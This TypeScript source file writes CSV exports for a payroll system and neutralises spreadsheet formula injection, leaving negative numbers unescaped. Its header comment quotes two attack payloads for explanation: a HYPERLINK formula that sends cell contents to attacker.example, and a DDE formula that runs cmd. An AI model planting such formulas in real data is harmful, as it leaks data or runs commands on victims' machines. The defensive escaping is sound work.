/**
 * CSV writing, with the spreadsheet-injection problem taken seriously.
 *
 * A CSV is not an inert data file. Excel, LibreOffice and Google Sheets all
 * interpret a cell beginning `=`, `+`, `-`, `@`, tab or carriage return as a
 * formula. An employee who sets their own address to
 *
 *     =HYPERLINK("https://attacker.example/?x="&A1&B1,"Click")
 *
 * has planted something that runs in the finance manager's spreadsheet when
 * they export the payroll register — reading neighbouring cells and shipping
 * them off-site. `=cmd|'/c calc'!A1` is the same trick aimed at DDE. The data
 * is stored perfectly safely; the danger only appears at the moment it is
 * written out, so this is the right place to deal with it.
 *
 * The mitigation is to prefix a dangerous cell with an apostrophe, which every
 * spreadsheet reads as "this is text". That has a cost: it changes the value.
 * So it is applied only where it is genuinely needed.
 *
 * The nuance that matters for payroll: a deduction is written `-450.00`, and a
 * negative number begins with `-`. Blindly escaping every leading `-` would
 * turn every deduction in the file into text, and the finance manager's SUM
 * would silently come out wrong. Numbers are therefore recognised and left
 * alone. This is the difference between a mitigation that gets kept and one
 * that gets switched off the first time it corrupts a reconciliation.
 */

/**
 * A value that spreadsheets will read as a number, and which is therefore safe
 * to leave unescaped even when it begins with `-` or `+`.
 *
 * Deliberately strict. `-1,200.00` is not matched, because the thousands
 * separator makes it text to a spreadsheet anyway, and `-1E5` is not matched
 * because scientific notation is not something this system emits.
 */
const NUMERIC = /^[+-]?(\d+\.?\d*|\.\d+)$/;

/** The characters a spreadsheet treats as the start of a formula. */
const FORMULA_LEAD = /^[=+\-@\t\r]/;

/**
 * Neutralise a single value for spreadsheet consumption.
 * Exported for direct testing — the escaping rule is the security control, so
 * it should be assertable without going through a whole export.
 */
export function neutraliseCell(value: unknown): string {
  if (value === null || value === undefined) return "";

  const s =
    value instanceof Date
      ? value.toISOString()
      : typeof value === "object"
        ? JSON.stringify(value)
        : String(value);

  if (s === "") return "";
  if (!FORMULA_LEAD.test(s)) return s;
  // A genuine number keeps its sign and stays a number.
  if (NUMERIC.test(s)) return s;
  return `'${s}`;
}

/** RFC 4180 quoting, applied after neutralisation. */
function quote(s: string): string {
  return /[",\r\n]/.test(s) ? `"${s.replaceAll('"', '""')}"` : s;
}

export interface CsvOptions {
  /**
   * Prepend a UTF-8 byte order mark. Excel on Windows assumes the system code
   * page without one, so a name like "Chipo Ncube-Şahin" arrives mangled.
   * On by default; off for machine-to-machine consumers that choke on it.
   */
  bom?: boolean;
  /** Column headings. Defaults to the column keys with underscores removed. */
  headings?: string[];
}

export function toCsv(
  columns: string[],
  rows: Record<string, unknown>[],
  options: CsvOptions = {},
): string {
  const { bom = true } = options;
  const headings =
    options.headings ?? columns.map((c) => c.replaceAll("_", " "));

  const header = headings.map((h) => quote(neutraliseCell(h))).join(",");
  const body = rows.map((row) =>
    columns.map((c) => quote(neutraliseCell(row[c]))).join(","),
  );

  return (bom ? "﻿" : "") + [header, ...body].join("\r\n");
}
